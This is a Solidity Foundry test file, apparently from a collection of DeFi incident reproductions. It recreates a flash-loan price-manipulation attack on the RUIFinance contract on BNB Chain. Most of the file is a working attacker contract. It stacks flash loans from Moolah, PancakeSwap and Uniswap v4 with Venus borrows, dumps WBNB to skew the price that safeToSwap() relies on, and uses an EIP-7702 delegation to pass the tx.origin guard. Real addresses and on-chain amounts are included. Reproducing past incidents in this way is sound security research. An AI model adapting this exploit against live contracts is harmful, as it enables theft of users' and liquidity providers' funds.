// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// @KeyInfo - Total Lost : ~152K USD (331.4 WBNB out of the RUI/WBNB pair; attackers +93.3014 and +90.4710 WBNB)
// Attackers : https://bscscan.com/address/0x440C5d32c7De73Bf3DC8b8Fc81DB281640C72789
//             https://bscscan.com/address/0xd818c3932AD7eCA5552B5C82506a4e9D49FAF16E (both EIP-7702, one payout address)
// Vulnerable Contract : https://bscscan.com/address/0xA8918CA611f043aA758c8faCc569591c77702661 (RUIFinance)
// Attack Tx : https://bscscan.com/tx/0xe7c2f8b7ea5a4f85183d709c046cf35c0e2b4380878d6bda3adc637ff4a764ed
//             https://bscscan.com/tx/0x9da859413451f249a44fdea2d9e005d7c843dcfb2a0359792215b2e3e18272ca
//             (block 142242875, index 2 and 3)

// @Analysis
// safeToSwap() pays a member a fixed USDT value in RUI, converted with PancakeSwap getAmountsIn on RUI -> WBNB -> USDT,
// i.e. at the current reserves. Selling flash borrowed WBNB into WBNB/USDT makes WBNB cheap in USDT, so the same
// 47.5 USDT buys far more RUI. The attacker restores the pool and sells the RUI into RUI/WBNB.
// The only guard is msg.sender == tx.origin, which an EIP-7702 account running its own code passes.
// 1. Flash loan WBNB, BTCB and USDT (Lista Moolah, PancakeSwap Infinity and V3, Uniswap v4), borrow BNB and WBNB on Venus.
// 2. Join RUIFinance (bind an inviter, safeMint(1) for 100 USDT) at the undistorted price.
// 3. Sell WBNB into WBNB/USDT, call safeToSwap(), buy WBNB back, sell the RUI into RUI/WBNB.
// 4. Repay Venus and the flash loans. The two attack transactions of the block are reproduced, one after the other.
// The flash loan, borrow and swap amounts are the on-chain ones. The attackers were members already, the account here
// joins inside the same transaction, so the gains (93.059 and 90.143 WBNB) are below the on-chain 93.301 and 90.471.
//
// The attacking account must be tx.origin and run its own code. The test uses its own key: the inline forge-config
// makes that key's address the test sender, and a real EIP-7702 delegation is signed with it. No prank, deal or store.
//   forge test --contracts src/test/2026-12/RUIFinance_exp.sol -vvv --evm-version prague

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWBNB is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IVToken is IERC20 {
    function mint(uint256) external returns (uint256);
    function borrow(uint256) external returns (uint256);
    function redeem(uint256) external returns (uint256);
    function exchangeRateCurrent() external returns (uint256);
    function borrowBalanceCurrent(address) external returns (uint256);
}

interface IVBNB {
    function borrow(uint256) external returns (uint256);
    function repayBorrow() external payable;
    function borrowBalanceCurrent(address) external returns (uint256);
}

interface IVWBNB {
    function borrow(uint256) external returns (uint256);
    function repayBorrow(uint256) external returns (uint256);
    function borrowBalanceCurrent(address) external returns (uint256);
}

interface IComptroller {
    function enterMarkets(address[] calldata) external returns (uint256[] memory);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

// PancakeSwap Infinity Vault and Uniswap v4 PoolManager share these
interface IVault {
    function lock(bytes calldata) external returns (bytes memory);
    function unlock(bytes calldata) external returns (bytes memory);
    function take(address currency, address to, uint256 amount) external;
    function sync(address currency) external;
    function settle() external payable returns (uint256);
}

interface IV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouter {
    function getAmountsIn(uint256, address[] calldata) external view returns (uint256[] memory);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(uint256, uint256, address[] calldata, address, uint256)
        external;
    function swapTokensForExactTokens(uint256, uint256, address[] calldata, address, uint256) external;
}

interface IRUIFinance {
    function safeMint(uint8) external;
    function safeToSwap() external;
}

IWBNB constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant BTCB = IERC20(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c);
IERC20 constant RUI = IERC20(0x76cD541341bF2089479e203039Ef746383ADA4bd);
IRUIFinance constant FINANCE = IRUIFinance(0xA8918CA611f043aA758c8faCc569591c77702661);
address constant RELSHIP = 0x62166fb13879ceF62eA13798D61190790c8a9589;
address constant INVITER = 0x3dFbC3e592d48A9540037d16c43C1E6603dCc301; // the inviter 0xd818... bound to
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
IVault constant INFINITY = IVault(0x238a358808379702088667322f80aC48bAd5e6c4);
IVault constant V4 = IVault(0x28e2Ea090877bF75740558f6BFB36A5ffeE9e9dF);
IV3Pool constant V3_A = IV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849);
IV3Pool constant V3_B = IV3Pool(0x62Edaf2a56c9FB55be5F9B1399Ac067f6a37013b);
IV3Pool constant V3_C = IV3Pool(0x92b7807bF19b7DDdf89b706143896d05228f3121);
IVToken constant VBTC = IVToken(0x882C173bC7Ff3b7786CA16dfeD3DFFfb9Ee7847B);
IVToken constant VUSDT = IVToken(0xfD5840Cd36d94D7229439859C0112a4185BC0255);
IVBNB constant VBNB = IVBNB(0xA07c5b74C9B40447a954e1466938b865b6BBea36);
IVWBNB constant VWBNB = IVWBNB(0x6bCa74586218dB34cdB402295796b79663d816e9);
IComptroller constant COMPTROLLER = IComptroller(0xfD36E2c2a6789Db23113685031d7F16329158384);

// amounts of one on-chain attack transaction
struct Params {
    uint256 v3bFlash;
    uint256 usdtSupply;
    uint256 bnbBorrow;
    uint256 wbnbBorrow;
    uint256 dump; // WBNB sold into WBNB/USDT
}

// Code of the attacking account, attached with EIP-7702
contract RuiSpotAttacker {
    Params p;

    uint256 constant FLASH_WBNB = 166771677408694219375306;
    uint256 constant FLASH_BTCB = 2470194810972145153794;
    uint256 constant FLASH_USDT = 972160689261326836622788;
    uint256 constant INF_BNB = 8885036851920157065984;
    uint256 constant INF_WBNB = 600 ether;
    uint256 constant INF_USDT = 26_000_000 ether;
    uint256 constant V4_BNB = 15817274701198617496765;
    uint256 constant V4_BTCB = 135 ether;
    uint256 constant V4_USDT = 7751864272662767903853402;
    uint256 constant V3A_WBNB = 9200 ether;
    uint256 constant V3C_USDT = 28_000_000 ether;
    uint256 constant BTCB_SUPPLY = 2605194810971996002538;

    function attack(Params calldata params) external {
        p = params;
        WBNB.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(ROUTER), type(uint256).max);
        RUI.approve(address(ROUTER), type(uint256).max);
        MOOLAH.flashLoan(address(WBNB), FLASH_WBNB, abi.encode(uint256(1)));
    }

    function onMoolahFlashLoan(uint256 amount, bytes calldata data) external {
        require(msg.sender == address(MOOLAH));
        uint256 step = abi.decode(data, (uint256));
        if (step == 1) {
            MOOLAH.flashLoan(address(BTCB), FLASH_BTCB, abi.encode(uint256(2)));
            WBNB.approve(address(MOOLAH), amount);
        } else if (step == 2) {
            MOOLAH.flashLoan(address(USDT), FLASH_USDT, abi.encode(uint256(3)));
            BTCB.approve(address(MOOLAH), amount);
        } else {
            INFINITY.lock("");
            USDT.approve(address(MOOLAH), amount);
        }
    }

    function lockAcquired(bytes calldata) external returns (bytes memory) {
        require(msg.sender == address(INFINITY));
        INFINITY.take(address(0), address(this), INF_BNB);
        INFINITY.take(address(WBNB), address(this), INF_WBNB);
        INFINITY.take(address(USDT), address(this), INF_USDT);
        V4.unlock("");
        WBNB.withdraw(INF_BNB);
        INFINITY.settle{value: INF_BNB}();
        repay(INFINITY, address(WBNB), INF_WBNB);
        repay(INFINITY, address(USDT), INF_USDT);
        return "";
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == address(V4));
        V4.take(address(0), address(this), V4_BNB);
        V4.take(address(BTCB), address(this), V4_BTCB);
        V4.take(address(USDT), address(this), V4_USDT);
        V3_A.flash(address(this), 0, V3A_WBNB, abi.encode(uint256(1)));
        WBNB.withdraw(V4_BNB);
        V4.settle{value: V4_BNB}();
        repay(V4, address(BTCB), V4_BTCB);
        repay(V4, address(USDT), V4_USDT);
        return "";
    }

    function repay(IVault vault, address token, uint256 amount) internal {
        vault.sync(token);
        IERC20(token).transfer(address(vault), amount);
        vault.settle();
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata data) external {
        uint256 step = abi.decode(data, (uint256));
        if (step == 1) {
            require(msg.sender == address(V3_A));
            V3_B.flash(address(this), 0, p.v3bFlash, abi.encode(uint256(2)));
            WBNB.transfer(msg.sender, V3A_WBNB + fee1);
        } else if (step == 2) {
            require(msg.sender == address(V3_B));
            V3_C.flash(address(this), V3C_USDT, 0, abi.encode(uint256(3)));
            WBNB.transfer(msg.sender, p.v3bFlash + fee1);
        } else {
            require(msg.sender == address(V3_C));
            manipulate();
            USDT.transfer(msg.sender, V3C_USDT + fee0);
        }
    }

    function manipulate() internal {
        // inviter binding and a 100 USDT membership, at the undistorted price
        // relShip is unverified; 0xf0cd5945 binds an inviter and reverts once bound, safeMint checks the result
        (bool ok,) = RELSHIP.call(abi.encodeWithSelector(bytes4(0xf0cd5945), INVITER));
        ok;
        USDT.approve(address(FINANCE), 100 ether);
        FINANCE.safeMint(1);
        uint256 usdtSupply = p.usdtSupply - 100 ether;
        VBTC.exchangeRateCurrent();
        BTCB.approve(address(VBTC), BTCB_SUPPLY);
        require(VBTC.mint(BTCB_SUPPLY) == 0, "mint vBTC");
        VUSDT.exchangeRateCurrent();
        USDT.approve(address(VUSDT), usdtSupply);
        require(VUSDT.mint(usdtSupply) == 0, "mint vUSDT");
        address[] memory markets = new address[](2);
        (markets[0], markets[1]) = (address(VBTC), address(VUSDT));
        COMPTROLLER.enterMarkets(markets);
        require(VBNB.borrow(p.bnbBorrow) == 0, "borrow BNB");
        require(VWBNB.borrow(p.wbnbBorrow) == 0, "borrow WBNB");
        WBNB.deposit{value: address(this).balance}();

        swap(address(WBNB), address(USDT), p.dump);
        FINANCE.safeToSwap(); // RUI paid at the distorted price
        // the whole USDT balance, as on chain: the dump output plus the 47.5 USDT refund
        swap(address(USDT), address(WBNB), USDT.balanceOf(address(this)));
        swap(address(RUI), address(WBNB), RUI.balanceOf(address(this)));

        uint256 debt = VBNB.borrowBalanceCurrent(address(this));
        WBNB.withdraw(p.bnbBorrow);
        VBNB.repayBorrow{value: debt < p.bnbBorrow ? debt : p.bnbBorrow}();
        VWBNB.borrowBalanceCurrent(address(this));
        WBNB.approve(address(VWBNB), p.wbnbBorrow);
        require(VWBNB.repayBorrow(p.wbnbBorrow) == 0, "repay WBNB");
        require(VBTC.redeem(VBTC.balanceOf(address(this))) == 0, "redeem vBTC");
        require(VUSDT.redeem(VUSDT.balanceOf(address(this))) == 0, "redeem vUSDT");

        // an account without left over dust is short a few wei of BTCB after the vToken round trip
        uint256 btcb = BTCB.balanceOf(address(this));
        if (btcb < FLASH_BTCB + V4_BTCB) {
            address[] memory toBtcb = new address[](2);
            (toBtcb[0], toBtcb[1]) = (address(WBNB), address(BTCB));
            ROUTER.swapTokensForExactTokens(
                FLASH_BTCB + V4_BTCB - btcb, type(uint256).max, toBtcb, address(this), block.timestamp
            );
        }

        // swap just enough WBNB to cover the USDT flash loans and their fees
        uint256 owed = FLASH_USDT + INF_USDT + V4_USDT + V3C_USDT + 2800 ether;
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(WBNB), address(USDT));
        swap(address(WBNB), address(USDT), ROUTER.getAmountsIn(owed - USDT.balanceOf(address(this)), path)[0]);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }

    receive() external payable {}
}

library RuiAttacks {
    // 0xe7c2f8b7...
    function first() internal pure returns (Params memory) {
        return Params({
            v3bFlash: 6664061484894662614094,
            usdtSupply: 62724024961924094688806509,
            bnbBorrow: 250913529664575090603299,
            wbnbBorrow: 73650819580574128480380,
            dump: 532502399691856875635828
        });
    }

    // 0x9da85941...
    function second() internal pure returns (Params memory) {
        return Params({
            v3bFlash: 6664721226981667185694,
            usdtSupply: 62724024961924094688806510,
            bnbBorrow: 250913524133544752520035,
            wbnbBorrow: 68880028024565798541562,
            dump: 527732262346905212185346
        });
    }
}

/// forge-config: default.sender = "0x82264aFd45Ca1Ed834f45dd2cFA7a5fb4B79D5Ef"
/// forge-config: default.evm_version = "prague"
contract RUIFinanceSpotExploit is Test {
    uint256 constant KEY = uint256(keccak256("rui poc account")); // our test key, address = the sender above
    bytes32 constant FIRST_TX = 0xe7c2f8b7ea5a4f85183d709c046cf35c0e2b4380878d6bda3adc637ff4a764ed;
    uint256 constant PROFIT_1 = 93301439317133432874; // on-chain WBNB gain of 0x440c...
    uint256 constant PROFIT_2 = 90471011405980940748; // on-chain WBNB gain of 0xd818...

    function setUp() public {
        // state right before the first attack transaction (the two earlier transactions of the block are replayed)
        vm.createSelectFork("bsc", FIRST_TX);
        vm.label(address(FINANCE), "RUIFinance");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(USDT), "USDT");
        vm.label(address(BTCB), "BTCB");
        vm.label(address(RUI), "RUI");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function testExploit() public {
        address account = vm.addr(KEY);
        assertEq(tx.origin, account, "test sender is not the delegating account");
        address impl = address(new RuiSpotAttacker());
        vm.signAndAttachDelegation(impl, KEY);
        assertEq(WBNB.balanceOf(account) + USDT.balanceOf(account), 0, "starts with nothing");

        RuiSpotAttacker(payable(account)).attack(RuiAttacks.first());
        uint256 first = WBNB.balanceOf(account);
        RuiSpotAttacker(payable(account)).attack(RuiAttacks.second());
        uint256 second = WBNB.balanceOf(account) - first;

        emit log_named_decimal_uint("first attack WBNB profit", first, 18);
        emit log_named_decimal_uint("on chain                ", PROFIT_1, 18);
        emit log_named_decimal_uint("second attack WBNB profit", second, 18);
        emit log_named_decimal_uint("on chain                 ", PROFIT_2, 18);
        assertGt(first, 93 ether);
        assertGt(second, 90 ether);
    }
}
